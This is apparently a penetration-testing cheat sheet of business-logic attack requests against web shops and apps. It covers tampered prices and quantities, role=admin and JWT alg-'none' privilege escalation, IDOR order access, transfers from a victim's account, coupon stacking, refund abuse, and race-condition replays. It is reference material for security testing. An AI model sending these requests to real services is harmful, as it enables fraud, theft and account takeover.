---
title: "Business Logic Cheat Sheet: Workflow, Pricing and Coupon Flaws"
description: >-
  Business logic testing examples for pricing, quantities, hidden fields, workflow steps, coupons, refunds, trust assumptions and repeated actions.
icon: scale-balanced
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Business Logic

## Business Logic — Cheat Sheet

{% hint style="info" %}
**What is Business Logic?**

Business logic vulnerabilities break application rules while using otherwise valid requests. Tests focus on the intended invariant, such as who can perform an action, which workflow steps are required, or how totals and limits should be calculated.
{% endhint %}

<details open>

<summary>Price &amp; Quantity Manipulation</summary>

{% code title="Carts/checkout that echo price in the request body" overflow="wrap" %}
```text
POST /cart/add
{"product_id":1337,"price":0.01,"qty":1}
```
{% endcode %}

{% code title="Order math that allows negative or signed quantities" overflow="wrap" %}
```text
POST /checkout
{"items":[{"sku":"A1","qty":-1,"price":100}]}
```
{% endcode %}

{% code title="Multi-currency checkout / payment gateways" overflow="wrap" %}
```text
POST /api/order
{"amount":1000.00,"currency":"VND"}  // then change to a weaker currency or omit it
```
{% endcode %}

{% code title="APIs that accept both unit price and precomputed totals" overflow="wrap" %}
```text
POST /cart/update
{"line_id":5,"qty":2,"unit_price":50,"line_total":1}
```
{% endcode %}

{% code title="Float-based pricing without server-side rounding rules" overflow="wrap" %}
```text
POST /checkout
{"price":99.99}  →  resend as {"price":99.999999}
```
{% endcode %}

</details>

<details open>

<summary>Parameter Tampering &amp; Hidden Fields</summary>

{% code title="Frameworks with auto-binding (Rails, Spring, Laravel)" overflow="wrap" %}
```text
POST /profile/update
user_id=1001&role=admin&email=tester@example.com
```
{% endcode %}

{% code title="Sequential or guessable object references" overflow="wrap" %}
```text
GET /api/v1/orders/1002   (your order is 1003)
```
{% endcode %}

{% code title="Entitlement and verification flags in request body" overflow="wrap" %}
```text
PATCH /api/account
{"id":"<victim_uuid>","verified":true,"plan":"enterprise"}
```
{% endcode %}

{% code title="Reporting/export endpoints with scope params" overflow="wrap" %}
```text
GET /export?format=pdf&account=ALL   (was account=self)
```
{% endcode %}

</details>

<details open>

<summary>Workflow &amp; Step Bypass</summary>

{% code title="Multi-step checkout / onboarding wizards" overflow="wrap" %}
```text
Skip /checkout/step2 (payment) → POST /checkout/step3 (confirm) directly
```
{% endcode %}

{% code title="Password reset / email-verification flows" overflow="wrap" %}
```text
POST /password/reset/confirm
{"token":"","user":"victim","new_password":"P@ss1"}
```
{% endcode %}

{% code title="Order/ticket/approval state machines" overflow="wrap" %}
```text
POST /order/12345/status
{"status":"shipped"}   (without paying)
```
{% endcode %}

{% code title="Free trials, one-time offers, usage quotas" overflow="wrap" %}
```text
Complete free trial signup → DELETE /subscription → re-POST /trial/start
```
{% endcode %}

{% code title="Checkout where cart is validated early then committed" overflow="wrap" %}
```text
GET /cart?step=review → tamper shipping=FREE_EXPRESS then POST without re-validating cart
```
{% endcode %}

</details>

<details open>

<summary>Coupon, Discount &amp; Refund Abuse</summary>

{% code title="Discount engines without idempotent application" overflow="wrap" %}
```text
POST /cart/coupon
{"code":"SAVE10"}  → repeat the request 3x
```
{% endcode %}

{% code title="Multiple-coupon carts" overflow="wrap" %}
```text
POST /cart/coupon
{"code":"WELCOME20"}&{"code":"STUDENT15"}&{"code":"BLACKFRIDAY"}
```
{% endcode %}

{% code title="Gift cards / store credit redemption" overflow="wrap" %}
```text
POST /giftcard/apply
{"code":"ABCD-1234","amount":50}  // server should derive amount
```
{% endcode %}

{% code title="Refund/return workflows" overflow="wrap" %}
```text
Place order with 100% coupon → request refund → keep goods/credit
```
{% endcode %}

{% code title="Client-supplied coupon eligibility constraints" overflow="wrap" %}
```text
POST /coupon/validate {"code":"VIP50","min_spend":0}
```
{% endcode %}

</details>

<details open>

<summary>Role, Privilege &amp; Trust Assumptions</summary>

{% code title="Authz decisions based on client-held state" overflow="wrap" %}
```http
Cookie: role=user;  →  Cookie: role=admin;
```
{% endcode %}

{% code title="JWT-based sessions (verify lib config)" overflow="wrap" %}
```text
JWT header: {"alg":"none"}  with stripped signature, payload {"sub":"victim","role":"admin"}
```
{% endcode %}

{% code title="Admin/privileged endpoints lacking server-side authz" overflow="wrap" %}
```text
GET /admin/users   with a normal user session (no UI link)
```
{% endcode %}

{% code title="Funds/resource transfer with client-supplied owner" overflow="wrap" %}
```text
POST /api/transfer
{"from":"<victim_account>","to":"<my_account>","amount":100}
```
{% endcode %}

</details>

<details open>

<summary>Replay &amp; Race Conditions</summary>

{% code title="Balance, voucher, and inventory decrements" overflow="wrap" %}
```text
Capture POST /giftcard/redeem → replay 10x concurrently (same code/token)
```
{% endcode %}

{% code title="Single-use codes, one-per-account limits" overflow="wrap" %}
```text
POST /coupon/apply (single-use) → 20 parallel requests in one TCP burst (last-byte sync)
```
{% endcode %}

{% code title="Payment/webhook callbacks without nonce/idempotency" overflow="wrap" %}
```text
Capture signed payment callback → replay POST /payment/webhook unchanged
```
{% endcode %}

{% code title="Wallets, points, inventory reservations" overflow="wrap" %}
```text
Withdraw full balance: 5 concurrent POST /wallet/withdraw {"amount":<balance>}
```
{% endcode %}

</details>
